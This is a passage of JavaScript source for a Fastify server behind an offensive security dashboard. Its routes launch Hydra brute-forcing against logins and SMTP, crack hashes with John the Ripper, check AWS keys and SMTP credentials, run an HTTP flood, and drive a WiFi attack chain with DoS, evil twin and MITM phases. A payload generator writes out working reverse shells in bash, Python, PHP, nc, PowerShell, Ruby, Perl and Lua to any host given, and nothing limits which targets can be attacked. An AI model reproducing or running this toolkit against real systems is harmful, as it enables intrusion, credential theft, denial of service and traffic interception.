  if (!target || !service || !username) return reply.code(400).send({ error: 'Missing target, service or username' });
  const hydraPath = toolPaths.hydra;
  if (!fs.existsSync(hydraPath)) return reply.code(400).send({ error: 'Hydra not installed' });
  const args = ['-l', username, '-P', passwordList || '/home/mass/pentest/wordlists/common.txt', '-t', String(threads || 16), '-o', `/tmp/hydra_${Date.now()}.txt`, `${service}://${target}`];
  if (port) args.push('-s', String(port));
  if (service === 'http-post-form') {
    const formIdx = args.indexOf('http-post-form://');
    if (formIdx >= 0) args[formIdx] = `http-post-form://${target}/login:user=${username}&pass=^PASS^:F=incorrect`;
  }
  const result = runToolStream('hydra', args, { timeout: 300000 });
  return { ok: true, id: result.id };
});

// Hydra services list
fastify.get('/api/hydra/services', async () => {
  const hydraPath = toolPaths.hydra;
  if (!fs.existsSync(hydraPath)) return { services: [] };
  return new Promise((resolve) => {
    const proc = spawn(hydraPath, ['-h'], { timeout: 5000 });
    let out = '';
    proc.stdout.on('data', d => out += d.toString());
    proc.on('close', () => {
      const lines = out.split('\n').filter(l => l.includes('://') || l.includes('  '));
      resolve({ services: lines.slice(0, 40).map(l => l.trim()) });
    });
  });
});

// Stop hydra job
fastify.post('/api/hydra/stop/:id', async (req) => { const ok = stopToolRun(req.params.id); return { ok }; });

// John the Ripper Crack
fastify.post('/api/john/crack', async (req, reply) => {
  let hashContent = '';
  let format = 'auto';
  let wordlist = '/home/mass/pentest/wordlists/common.txt';
  try {
    for await (const part of req.parts()) {
      if (part.file) { hashContent = (await part.toBuffer()).toString(); }
      else if (part.fieldname === 'format') format = part.value;
      else if (part.fieldname === 'wordlist') wordlist = part.value;
      else if (part.fieldname === 'hash') hashContent = part.value;
    }
  } catch (e) { return reply.code(400).send({ error: e.message }); }
  if (!hashContent) return reply.code(400).send({ error: 'No hash provided' });
  const hashFile = `/tmp/john_hash_${Date.now()}.txt`;
  fs.writeFileSync(hashFile, hashContent);
  const johnPath = toolPaths.john;
  if (!fs.existsSync(johnPath)) return reply.code(400).send({ error: 'John not installed' });
  const args = [hashFile, '--wordlist=' + wordlist];
  if (format !== 'auto') args.push('--format=' + format);
  const result = runToolStream('john', args, { timeout: 600000, env: { ...process.env, HOME: process.env.HOME } });
  return { ok: true, id: result.id, hashFile };
});

// John hash identifier
fastify.post('/api/john/hashid', async (req) => {
  const { hash } = req.body || {};
  if (!hash) return { error: 'No hash provided' };
  let type = 'unknown';
  if (hash.startsWith('$1$')) type = 'MD5 Crypt (phpBB, etc.)';
  else if (hash.startsWith('$2a$') || hash.startsWith('$2b$') || hash.startsWith('$2y$')) type = 'bcrypt';
  else if (hash.startsWith('$5$')) type = 'SHA-256 Crypt';
  else if (hash.startsWith('$6$')) type = 'SHA-512 Crypt (/etc/shadow)';
  else if (hash.startsWith('$P$') || hash.startsWith('$H$')) type = 'phpBB/MD5 Crypt';
  else if (hash.length === 32 && /^[a-f0-9]{32}$/i.test(hash)) type = 'MD5';
  else if (hash.length === 40 && /^[a-f0-9]{40}$/i.test(hash)) type = 'SHA-1';
  else if (hash.length === 64 && /^[a-f0-9]{64}$/i.test(hash)) type = 'SHA-256';
  else if (hash.length === 128 && /^[a-f0-9]{128}$/i.test(hash)) type = 'SHA-512';
  else if (hash.startsWith('{SHA}')) type = 'SHA-1 Base64';
  else if (hash.startsWith('{SSHA}')) type = 'SSHA';
  else if (hash.startsWith('{MD5}')) type = 'MD5 Base64';
  else if (hash.includes(':') && hash.split(':').length === 2) type = 'NTLM/NetNTLM';
  return { ok: true, hash: hash.substring(0, 80), detectedType: type, johnFormat: type };
});

// John formats
fastify.get('/api/john/formats', async () => {
  const johnPath = toolPaths.john;
  if (!fs.existsSync(johnPath)) return { formats: [] };
  return new Promise((resolve) => {
    const proc = spawn(johnPath, ['--list=formats'], { timeout: 10000 });
    let out = '';
    proc.stdout.on('data', d => out += d.toString());
    proc.on('close', () => resolve({ formats: out.split('\n').filter(l => l.trim()).slice(0, 50) }));
  });
});

// AWS Key Validator
fastify.post('/api/aws/validate-keys', async (req) => {
  const { accessKey, secretKey } = req.body || {};
  if (!accessKey || !secretKey) return { error: 'Missing access or secret key' };
  // Validate format
  if (!/^(AKIA|ASIA)[0-9A-Z]{16}$/.test(accessKey)) return { ok: false, error: 'Invalid access key format', valid: false };
  // Check with AWS CLI if available
  const awsPath = toolPaths.aws;
  if (fs.existsSync(awsPath)) {
    try {
      const env = { ...process.env, AWS_ACCESS_KEY_ID: accessKey, AWS_SECRET_ACCESS_KEY: secretKey, AWS_DEFAULT_REGION: 'us-east-1' };
      const result = execSync(`${awsPath} sts get-caller-identity --output json`, { env, timeout: 10000, stdio: ['ignore', 'pipe', 'pipe'] });
      const parsed = JSON.parse(result.toString());
      return { ok: true, valid: true, arn: parsed.Arn, accountId: parsed.Account, userId: parsed.UserId, username: parsed.Arn.split('/').pop() || 'unknown' };
    } catch (e) {
      const msg = e.stderr ? e.stderr.toString() : e.message;
      if (msg.includes('InvalidAccessKeyId') || msg.includes('SignatureDoesNotMatch')) return { ok: true, valid: false, error: 'Key invalid or disabled' };
      return { ok: true, valid: false, error: msg.substring(0, 200) };
    }
  }
  // Basic heuristic validation
  return { ok: true, valid: true, note: 'Format valid. Install aws-cli for full validation', format: 'AKIA format valid' };
});

// SMTP Credential Checker
fastify.post('/api/smtp/check', async (req) => {
  const { host, port, username, password } = req.body || {};
  if (!host || !port || !username) return { error: 'Missing host, port or username' };
  const p = parseInt(port) || 587;
  return new Promise((resolve) => {
    const useTLS = p === 465;
    const sock = useTLS ? tls.connect(p, host, { rejectUnauthorized: false }) : net.connect(p, host);
    let buf = '', authed = false, step = 0, capabilities = [];

    sock.setTimeout(10000);
    sock.on('connect', () => { /* connected */ });
    sock.on('data', (data) => {
      buf += data.toString();
      const lines = buf.split('\r\n');
      buf = lines.pop() || '';
      for (const line of lines) {
        if (step === 0 && line.startsWith('220')) {
          sock.write('EHLO omni-checker\r\n');
          step = 1;
        } else if (step === 1 && (line.startsWith('250') || line.startsWith('220'))) {
          capabilities.push(line);
          if (line.includes('AUTH') || line.includes('LOGIN')) {
            sock.write('AUTH LOGIN\r\n');
            step = 2;
          } else if (line.includes('250 ')) {
            sock.write('QUIT\r\n');
            step = 99;
          }
        } else if (step === 2 && line.startsWith('334')) {
          sock.write(Buffer.from(username).toString('base64') + '\r\n');
          step = 3;
        } else if (step === 3 && line.startsWith('334')) {
          if (password) sock.write(Buffer.from(password).toString('base64') + '\r\n');
          else sock.write('\r\n');
          step = 4;
        } else if (step === 4) {
          if (line.startsWith('235')) { authed = true; }
          sock.write('QUIT\r\n');
          step = 99;
        }
      }
    });
    sock.on('error', (e) => { sock.destroy(); resolve({ ok: false, error: e.message, authSuccess: false }); });
    sock.on('close', () => {
      resolve({ ok: true, host, port: p, authSuccess: authed, capabilities: capabilities.slice(0, 10), authSupported: capabilities.some(c => c.includes('AUTH')) });
    });
  });
});

// Brute force SMTP via Hydra
fastify.post('/api/smtp/brute', async (req) => {
  const { host, port, username, passwordList } = req.body || {};
  if (!host) return { error: 'Missing host' };
  const hydraPath = toolPaths.hydra;
  if (!fs.existsSync(hydraPath)) return { error: 'Hydra not installed' };
  const args = ['-l', username || 'admin', '-P', passwordList || '/home/mass/pentest/wordlists/common.txt', '-t', '8', '-s', String(port || 587), `smtp://${host}`];
  const result = runToolStream('hydra', args, { timeout: 300000 });
  return { ok: true, id: result.id };
});

// AWS Prowler audit
fastify.get('/api/aws/prowler', async () => {
  try {
    const p = execSync('which prowler', { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim();
    if (p) {
      const result = runToolStream('prowler', ['aws', '--json', '-o', '/tmp/prowler_out'], { timeout: 600000 });
      return { ok: true, id: result.id };
    }
  } catch {}
  return { ok: false, error: 'Prowler not installed' };
});

// Streaming tool launcher
fastify.post('/api/tool/stream/launch', async (req) => {
  const { tool, args, env } = req.body || {};
  if (!tool) return { error: 'Missing tool' };
  const result = runToolStream(tool, args || [], { env });
  return { ok: true, id: result.id, tool };
});

// Running tools management
fastify.get('/api/tools/running', async () => {
  const tools = Array.from(runningTools.entries()).map(([id, e]) => ({ id, tool: e.tool, args: e.args, startTime: e.startTime, elapsed: Date.now() - e.startTime }));
  return { tools };
});

fastify.post('/api/tools/stop/:id', async (req) => { const ok = stopToolRun(req.params.id); return { ok }; });

// ── Stress Test Routes ───────────────────────────────────────────────────
fastify.post('/api/flood/start', async (req, reply) => {
  const { target, threads, duration } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  const ok = startFlood(target, threads || 100, duration || 30);
  return { ok };
});
fastify.post('/api/flood/stop', async () => { stopFlood(); return { ok: true }; });
fastify.get('/api/flood/status', async () => ({ running: floodState.running, requests: floodState.requests, elapsed: floodState.startTime ? Date.now() - floodState.startTime : 0 }));

// ── Quick Tool Routes ────────────────────────────────────────────────────
fastify.post('/api/tool/run', async (req, reply) => {
  const { tool, args } = req.body || {};
  if (!tool || !toolPaths[tool]) return reply.code(400).send({ error: 'Unknown tool' });
  const id = crypto.randomUUID();
  const proc = spawn(resolveTool(tool), args || [], { env: process.env, timeout: 600000 });
  let stdout = '', stderr = '';
  proc.stdout.on('data', d => { stdout += d.toString(); });
  proc.stderr.on('data', d => { stderr += d.toString(); });
  proc.on('close', (code) => {});
  return { ok: true, id, tool, args };
});

fastify.get('/api/tool/stream/:id', async (req, reply) => { return { note: 'Use WebSocket for real-time tool output' }; });

// ── V6 Engine Routes ────────────────────────────────────────────────────
let v6State = { status: 'IDLE', target: null, startTime: null, findings: [], logs: [], metrics: null };

fastify.post('/api/v6/start', async (req, reply) => {
  if (v6State.status === 'RUNNING') return reply.code(400).send({ error: 'V6 already running' });
  const { target, stealth, chain } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  v6State = { status: 'RUNNING', target, startTime: Date.now(), findings: [], logs: [], metrics: null };
  broadcast({ type: 'v6-status', status: 'RUNNING', target });
  const worker = fork(path.join(ROOT, 'omni-worker.js'), [], { env: { ...process.env, HEADLESS: 'true' } });
  let rt = setTimeout(() => { worker.kill('SIGKILL'); v6State.status = 'IDLE'; broadcast({ type: 'v6-status', status: 'IDLE' }); }, 1800000);
  worker.on('message', async (msg) => {
    if (msg.type === 'v6-progress') { v6State.logs.push(msg); broadcast({ type: 'v6-log', entry: msg }); if (msg.finding) { v6State.findings.push(msg.finding); broadcast({ type: 'v6-finding', finding: msg.finding }); } }
    if (msg.type === 'v6-done') { clearTimeout(rt); v6State.status = 'IDLE'; v6State.metrics = msg.metrics; broadcast({ type: 'v6-complete', findings: msg.findings, metrics: msg.metrics }); worker.kill(); }
    if (msg.type === 'v6-error') { clearTimeout(rt); v6State.status = 'ERROR'; broadcast({ type: 'v6-error', error: msg.error }); worker.kill(); }
  });
  worker.on('exit', () => { clearTimeout(rt); if (v6State.status === 'RUNNING') { v6State.status = 'IDLE'; broadcast({ type: 'v6-status', status: 'IDLE' }); } });
  worker.send({ type: 'v6-start', target, stealth: stealth !== false, chain: chain !== false });
  return { ok: true };
});

fastify.post('/api/v6/stop', async () => { v6State.status = 'IDLE'; broadcast({ type: 'v6-status', status: 'IDLE' }); return { ok: true }; });
fastify.get('/api/v6/status', async () => ({ state: v6State.status, target: v6State.target, elapsed: v6State.startTime ? Date.now() - v6State.startTime : 0, findings: v6State.findings.length, metrics: v6State.metrics }));
fastify.get('/api/v6/logs', async () => ({ logs: v6State.logs.slice(-200) }));
fastify.get('/api/v6/findings', async () => ({ findings: v6State.findings }));

fastify.post('/api/v6/brain/analyze', async (req, reply) => {
  const { target, data } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try { const BrainV6 = require('./modules/phantom-brain-v6'); const brain = new BrainV6({ apiKey: process.env.OPENROUTER_API_KEY }); await brain.profileTarget(target); const state = brain.getState(); return { ok: true, profile: state.targetProfile, waf: state.wafType }; }
  catch (e) { return reply.code(500).send({ error: e.message }); }
});

fastify.post('/api/v6/stealth/check-waf', async (req, reply) => {
  const { target } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try { const StealthEnginePro = require('./modules/stealth-engine-pro'); const stealth = new StealthEnginePro({}); const result = await stealth.executeRequest(target); return { ok: true, wafDetected: result.wafDetected, wafProfile: result.wafProfile, statusCode: result.statusCode, latency: result.latency }; }
  catch (e) { return reply.code(500).send({ error: e.message }); }
});

fastify.post('/api/v6/encode-payload', async (req, reply) => {
  const { payload, wafType } = req.body || {};
  if (!payload) return reply.code(400).send({ error: 'Missing payload' });
  try { const StealthEnginePro = require('./modules/stealth-engine-pro'); const stealth = new StealthEnginePro({}); const encoded = stealth.encodePayload(payload, wafType); return { ok: true, original: payload, encoded, chain: stealth.encodingChain }; }
  catch (e) { return reply.code(500).send({ error: e.message }); }
});

fastify.get('/api/v6/intel', async (req, reply) => {
  try { const Intel = require('./modules/intel-amplifier'); const intel = new Intel({}); return { ok: true, profiles: intel.getProfilesSummary(), status: intel.getStatus() }; }
  catch (e) { return reply.code(500).send({ error: e.message }); }
});

fastify.get('/api/v6/chains', async () => ({ chains: [] }));
fastify.get('/api/v6/metrics', async () => ({ metrics: v6State.metrics }));

// ── WiFi MITM Routes ──────────────────────────────────────────────────────

// Configuration des callbacks WiFi MITM
wifiMITM.onLog((entry) => {
  wifiState.logs.push(entry);
  broadcast({ type: 'wifi-log', entry });
});

wifiMITM.onStatus((s) => {
  wifiState.status = s.status;
  wifiState.phase = s.phase;
  wifiState.phaseName = s.phaseName;
  broadcast({ type: 'wifi-status', state: wifiState.status, phase: s.phase, phaseName: s.phaseName });
});

wifiMITM.onFinding((finding) => {
  wifiState.findings.push(finding);
  broadcast({ type: 'wifi-finding', finding });
});

// Détection des outils et interfaces
fastify.get('/api/wifi/status', async () => {
  const tools = wifiInstaller.results || {};
  return { state: wifiState, tools: Object.keys(tools).length > 0 ? tools : null, interfaces: tools._interfaces || [] };
});

// Scan des outils installés
fastify.post('/api/wifi/detect', async () => {
  const tools = wifiInstaller.detectAll();
  wifiState.tools = tools;
  wifiState.interfaces = tools._interfaces || [];
  broadcast({ type: 'wifi-tools', tools });
  return { ok: true, tools, interfaces: tools._interfaces || [], iwInterfaces: tools._iwInterfaces || [] };
});

// Installation des outils
fastify.post('/api/wifi/install', async (req) => {
  const { tool } = req.body || {};
  if (tool) {
    const result = await wifiInstaller.installTool(tool);
    broadcast({ type: 'wifi-install-progress', ...result });
    return result;
  }
  wifiInstaller.installAll((progress) => {
    broadcast({ type: 'wifi-install-progress', ...progress });
  });
  return { ok: true, message: 'Installation started' };
});

// Scan des réseaux WiFi (Phase 1)
fastify.post('/api/wifi/scan', async (req) => {
  const { interface: iface, bssid, essid, channel } = req.body || {};
  const opts = { interface: iface, bssid, essid, channel };
  wifiMITM.state.targetBSSID = bssid || null;
  wifiMITM.state.targetESSID = essid || null;
  wifiMITM.state.targetChannel = channel || null;
  const result = await wifiMITM.phaseReconnaissance(opts);
  if (result.ok) {
    wifiState.networks = result.networks || [];
    wifiState.devices = result.devices || [];
  }
  return { ok: true, ...result };
});

// Phase 2 — Security Testing
fastify.post('/api/wifi/test', async (req) => {
  const opts = req.body || {};
  const result = await wifiMITM.phaseSecurityTest(opts);
  if (result.ok) wifiState.clients = result.clients || [];
  return { ok: true, ...result };
});

// Phase 3 — DoS
fastify.post('/api/wifi/dos', async (req) => {
  const opts = req.body || {};
  const result = await wifiMITM.phaseDoS(opts);
  return { ok: true, ...result };
});

// Phase 4 — Evil Twin
fastify.post('/api/wifi/evil-twin', async (req) => {
  const opts = req.body || {};
  const result = await wifiMITM.phaseEvilTwin(opts);
  return { ok: true, ...result };
});

// Phase 5 — MITM
fastify.post('/api/wifi/mitm', async (req) => {
  const opts = req.body || {};
  const result = await wifiMITM.phaseMITM(opts);
  return { ok: true, ...result };
});

// Attaque complète (toutes les phases)
fastify.post('/api/wifi/start', async (req) => {
  const opts = req.body || {};
  wifiState = { ...wifiState, status: 'RUNNING', phase: 0, logs: [], findings: [] };
  broadcast({ type: 'wifi-status', state: 'RUNNING', phase: 0, phaseName: 'Starting...' });
  const runFull = async () => {
    try {
      const result = await wifiMITM.runFullAttack(opts);
      if (!result.ok) broadcast({ type: 'wifi-status', state: 'ERROR', phase: result.phase || 0, phaseName: 'Failed' });
    } catch (e) {
      broadcast({ type: 'wifi-status', state: 'ERROR', phase: 0, phaseName: `Error: ${e.message}` });
    }
  };
  runFull();
  return { ok: true, message: 'WiFi attack started' };
});

// Arrêter toutes les opérations
fastify.post('/api/wifi/stop', async () => {
  wifiMITM.stop();
  try { execSync('airmon-ng stop wlan0mon 2>&1', { stdio: 'pipe' }); } catch {}
  wifiState = { ...wifiState, status: 'IDLE', phase: 0, phaseName: 'Stopped' };
  broadcast({ type: 'wifi-status', state: 'IDLE', phase: 0, phaseName: 'Stopped' });
  return { ok: true };
});

// Logs WiFi
fastify.get('/api/wifi/logs', async () => ({ logs: wifiState.logs.slice(-200) }));

// Findings WiFi
fastify.get('/api/wifi/findings', async () => ({ findings: wifiState.findings }));

// ── Guides API — Base de connaissances elite v2.0 ────────────────────────
fastify.get('/api/guides', async (req) => {
  const { cat, q } = req.query || {};
  let results = GUIDES;
  if (cat && cat !== 'all') results = results.filter(g => g.cat === cat);
  if (q) {
    const ql = q.toLowerCase();
    results = results.filter(g =>
      g.title.toLowerCase().includes(ql) || g.desc.toLowerCase().includes(ql) ||
      g.cat.toLowerCase().includes(ql) || (g.tags || []).some(t => t.toLowerCase().includes(ql))
    );
  }
  // Return metadata only (no heavy HTML detail in list)
  return results.map(g => ({
    id: g.id, cat: g.cat, title: g.title, badge: g.badge, desc: g.desc,
    level: g.level || 'intermediate', time: g.time || '5 min',
    hasCombos: !!(g.combos && g.combos.length),
    hasTips: !!(g.proTips && g.proTips.length),
  }));
});

fastify.get('/api/guides/:id', async (req, reply) => {
  const guide = GUIDES.find(g => g.id === req.params.id);
  if (!guide) return reply.code(404).send({ error: 'Guide not found' });
  return guide;  // Full guide with all sections, combos, tips
});

fastify.get('/api/guides/categories', async () => {
  const cats = [...new Set(GUIDES.map(g => g.cat))];
  return cats.map(c => ({
    id: c,
    label: ({ recon: 'Reconnaissance', web: 'Web Testing', exploit: 'Exploitation',
      network: 'Réseau', c2: 'C2 & Red Team', opsec: 'OPSEC & Stealth',
      cloud: 'Cloud Exploitation', cracking: 'Password Cracking',
      workflow: 'Workflows & Méthodologies' })[c] || c,
    count: GUIDES.filter(g => g.cat === c).length,
  }));
});

// ── Extra API Routes ─────────────────────────────────────────────────────
fastify.get('/api/health', async () => {
  const uptime = process.uptime();
  const hours = Math.floor(uptime / 3600);
  const minutes = Math.floor((uptime % 3600) / 60);
  const uptimeStr = `${hours}h ${minutes}m`;
  return { ok: true, uptime: uptimeStr, uptimeSec: uptime, memory: process.memoryUsage().rss, version: '7.0.0-v7' };
});

fastify.delete('/api/sessions/:file', async (req, reply) => {
  const p = path.join(LOG_DIR, path.basename(req.params.file));
  if (!fs.existsSync(p)) return reply.code(404).send({ error: 'Not found' });
  fs.unlinkSync(p);
  return { ok: true };
});

fastify.get('/api/findings/export/:format', async (req, reply) => {
  const format = req.params.format;
  const findings = scanState.findings || [];
  if (format === 'csv') {
    let csv = 'Time,Target,Tool,Severity,Evidence\n';
    csv += findings.map(f => `"${new Date(f.time).toLocaleString()}","${(f.target||'')}","${(f.tool||'')}","${f.severity}","${((f.source||'').substring(0,200))}"`).join('\n');
    return reply.type('text/csv').send(csv);
  }
  return findings;
});

// ── Toolbox Routes ───────────────────────────────────────────────────────
fastify.get('/api/dns/lookup', async (req) => {
  const { domain, type } = req.query;
  if (!domain) return { error: 'Missing domain' };
  return new Promise((resolve) => {
    const proc = spawn('/usr/bin/dig', [domain, type || 'A', '+short'], { timeout: 15000 });
    let stdout = '', stderr = '';
    proc.stdout.on('data', d => stdout += d.toString());
    proc.stderr.on('data', d => stderr += d.toString());
    proc.on('close', (code) => resolve({ ok: code === 0, domain, type: type || 'A', results: stdout.trim().split('\n').filter(Boolean), error: stderr.trim() || null }));
    proc.on('error', () => resolve({ ok: false, error: 'dig not available' }));
  });
});

fastify.get('/api/whois/query', async (req) => {
  const { target } = req.query;
  if (!target) return { error: 'Missing target' };
  return new Promise((resolve) => {
    const proc = spawn('/usr/bin/whois', [target], { timeout: 20000 });
    let stdout = '', stderr = '';
    proc.stdout.on('data', d => stdout += d.toString());
    proc.stderr.on('data', d => stderr += d.toString());
    proc.on('close', (code) => {
      const lines = stdout.split('\n').filter(l => l.trim() && !l.startsWith('%'));
      resolve({ ok: code === 0, target, raw: stdout.substring(0, 4000), summary: lines.slice(0, 30) });
    });
    proc.on('error', () => resolve({ ok: false, error: 'whois not available' }));
  });
});

fastify.get('/api/ssl/info', async (req) => {
  const { host, port } = req.query;
  if (!host) return { error: 'Missing host' };
  return new Promise((resolve) => {
    const proc = spawn('/usr/bin/openssl', ['s_client', '-connect', `${host}:${parseInt(port) || 443}`, '-servername', host, '</dev/null', '2>/dev/null'], { timeout: 15000, shell: true });
    let stdout = '';
    proc.stdout.on('data', d => stdout += d.toString());
    proc.on('close', () => {
      const lines = stdout.split('\n').map(l => l.trim()).filter(Boolean);
      resolve({ ok: true, host, port: parseInt(port) || 443, subject: (lines.find(l => l.startsWith('subject=')) || 'N/A').replace('subject=', ''), issuer: (lines.find(l => l.startsWith('issuer=')) || 'N/A').replace('issuer=', ''), validFrom: (lines.find(l => l.startsWith('notBefore=')) || '').replace('notBefore=', ''), validTo: (lines.find(l => l.startsWith('notAfter=')) || '').replace('notAfter=', ''), raw: stdout.substring(0, 2000) });
    });
    proc.on('error', () => resolve({ ok: false, error: 'openssl not available' }));
  });
});

fastify.post('/api/encode', async (req) => {
  const { input, type, mode } = req.body || {};
  if (!input) return { error: 'Missing input' };
  try {
    let result = '';
    if (type === 'base64') result = mode === 'decode' ? Buffer.from(input, 'base64').toString('utf8') : Buffer.from(input).toString('base64');
    else if (type === 'hex') result = mode === 'decode' ? Buffer.from(input, 'hex').toString('utf8') : Buffer.from(input).toString('hex');
    else if (type === 'url') result = mode === 'decode' ? decodeURIComponent(input) : encodeURIComponent(input);
    else return { error: 'Unknown type' };
    return { ok: true, input, type, mode, result };
  } catch (e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/payload/generate', async (req) => {
  const { type, host, port, os } = req.body || {};
  if (!type || !host || !port) return { error: 'Missing type, host or port' };
  const payloads = {
    'bash': `bash -i >& /dev/tcp/${host}/${port} 0>&1`,
    'python': `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${host}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
    'php': `php -r '$sock=fsockopen("${host}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    'nc': `nc -e /bin/sh ${host} ${port}`,
    'powershell': `$client = New-Object System.Net.Sockets.TCPClient('${host}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`,
    'ruby': `ruby -rsocket -e 'spawn("sh",[:in,:out,:err]=>[TCPSocket.new("${host}",${port})])'`,
    'perl': `perl -e 'use Socket;$i="${host}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
    'xterm': `xterm -display ${host}:1`,
    'msfvenom': `msfvenom -p ${os === 'windows' ? 'windows' : 'linux'}/x64/shell_reverse_tcp LHOST=${host} LPORT=${port} -f elf -o shell.elf`,
    'lua': `lua5.3 -e 'local host, port = "${host}", ${port} local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, "r") local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'`
  };
  if (!payloads[type]) return { error: 'Unknown payload type' };
  return { ok: true, type, host, port, payload: payloads[type], payloads: Object.keys(payloads) };
});

fastify.post('/api/http/request', async (req) => {
  const { url: targetUrl, method, headers, body } = req.body || {};
  if (!targetUrl) return { error: 'Missing URL' };
  const parsed = url.parse(targetUrl);
  const mod = parsed.protocol === 'https:' ? https : http;
  const opts = { hostname: parsed.hostname, port: parsed.port || (parsed.protocol === 'https:' ? 443 : 80), path: parsed.path || '/', method: method || 'GET', headers: headers || { 'User-Agent': 'Mozilla/5.0', 'Accept': '*/*' }, timeout: 15000, rejectUnauthorized: false };
  return new Promise((resolve) => {
    const start = Date.now();
    const reqMod = mod.request(opts, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk.toString());
      res.on('end', () => resolve({ ok: true, statusCode: res.statusCode, statusMessage: res.statusMessage, headers: res.headers, elapsed: Date.now() - start, body: data.substring(0, 5000), bodyLength: data.length }));
    });
    reqMod.on('error', (e) => resolve({ ok: false, error: e.message }));
    if (body) reqMod.write(body);
    reqMod.end();
  });
});

fastify.post('/api/hash', async (req) => {
  const { input, type, mode } = req.body || {};
  if (!input) return { error: 'Missing input' };
  try {
    let result = '';
    if (mode === 'generate') {
      if (type === 'md5') result = crypto.createHash('md5').update(input).digest('hex');
      else if (type === 'sha1') result = crypto.createHash('sha1').update(input).digest('hex');
      else if (type === 'sha256') result = crypto.createHash('sha256').update(input).digest('hex');
      else if (type === 'sha512') result = crypto.createHash('sha512').update(input).digest('hex');
      else return { error: 'Unknown hash type' };
    } else return { error: 'Unknown mode' };
    return { ok: true, input, type, mode, result };
  } catch (e) { return { ok: false, error: e.message }; }
});

fastify.get('/api/targets/list', async () => {
  const targets = [...new Set(scanState.findings.map(f => f.target).filter(Boolean))];
  return { ok: true, count: targets.length, targets, status: scanState.status };
});

// ── Port Scan Route (Basic) ───────────────────────────────────────────────
fastify.post('/api/portscan', async (req) => {
  const { target, ports } = req.body || {};
  if (!target) return { error: 'Missing target' };
  const portList = ports ? ports.split(',').map(p => parseInt(p.trim())).filter(p => p > 0 && p < 65536) : [22, 80, 443, 8080, 8443, 3306, 5432, 6379, 27017];
  const results = [];
  const timeout = 2000;
  for (const port of portList.slice(0, 20)) {
    try {
      await new Promise((resolve) => {
        const s = new net.Socket();
        s.setTimeout(timeout);
        s.on('connect', () => { results.push({ port, open: true }); s.destroy(); resolve(); });
        s.on('timeout', () => { s.destroy(); resolve(); });
        s.on('error', () => { s.destroy(); resolve(); });
        s.connect(port, target);
      });
    } catch {}
  }
  return { ok: true, target, open: results.filter(r => r.open).map(r => r.port), scan: results };
});

// ── NMAP Advanced Routes ──────────────────────────────────────────────────

// NMAP: Launch streaming scan
fastify.post('/api/nmap/scan', async (req, reply) => {
  const { target, scanType, ports, scripts, flags, outputFormat } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  const nmapPath = toolPaths.nmap;
  if (!fs.existsSync(nmapPath)) return reply.code(400).send({ error: 'nmap not installed: sudo apt install nmap' });

  const args = [];
  const scanProfiles = {
    quick:       ['-T4', '-F', '--open'],
    comprehensive: ['-sV', '-sC', '-O', '--min-rate', '5000', '-T4', '--open', '-p-'],
    stealth:     ['-sS', '-T2', '-f', '--randomize-hosts', '--data-length', '15'],
    aggressive:  ['-A', '-T5', '-p-'],
    udp:         ['-sU', '-T4', '--top-ports', '200'],
    vuln:        ['-sV', '--script=vuln'],
    web:         ['-sV', '-p', '80,443,8080,8443,3000,5000,8000,8888', '--script=http-*'],
    smb:         ['-p', '445,139', '--script', 'smb-vuln-*,smb-enum-*'],
    firewall_bypass: ['-f', '-D', 'RND:10', '-sS', '--source-port', '53'],
    os_detect:   ['-O', '--osscan-guess', '-sV', '-T4'],
    network:     ['-sn', '--traceroute'],
    full_tcp:    ['-sT', '-p-', '--min-rate', '10000'],
  };

  const hasPorts = ports && scanType !== 'udp' && scanType !== 'smb';
  let profile = (scanProfiles[scanType] || scanProfiles.comprehensive).filter(a => !(hasPorts && (a === '-F' || a === '-p-')));
  const isRoot = !process.getuid || process.getuid() === 0;
  if (!isRoot) {
    const noOs = [];
    for (const a of profile) {
      if (a === '-O') continue;
      if (a === '-A') { noOs.push('-sC', '-sV'); continue; }
      noOs.push(a);
    }
    profile = noOs;
  }
  args.push(...profile);

  if (hasPorts) {
    args.push('-p', ports);
  }
  if (scripts) args.push('--script', scripts);
  if (flags) args.push(...flags.split(' ').filter(Boolean));

  const outFile = path.join(OUTPUT_DIR, `nmap_${Date.now()}`);
  if (outputFormat === 'xml' || outputFormat === 'all') args.push('-oX', outFile + '.xml');
  if (outputFormat === 'grep' || outputFormat === 'all') args.push('-oG', outFile + '.gnmap');
  args.push('-oN', outFile + '.txt');
  args.push(target);

  const result = runToolStream('nmap', args, { timeout: 1800000 });
  broadcast({ type: 'nmap-start', toolRunId: result.id, target, scanType, args });
  return { ok: true, id: result.id, target, scanType, args, outFile };
});

// NMAP: Stop a running scan
fastify.post('/api/nmap/stop/:id', async (req) => {
  const ok = stopToolRun(req.params.id);
  return { ok };
});

// NMAP: List available scan profiles
fastify.get('/api/nmap/profiles', async () => ({
  ok: true,
  profiles: [
    { id: 'quick', name: 'Quick Scan', desc: 'Fast scan — 100 most common ports', cmd: 'nmap -T4 -F --open TARGET', time: '~30s', risk: 'low' },
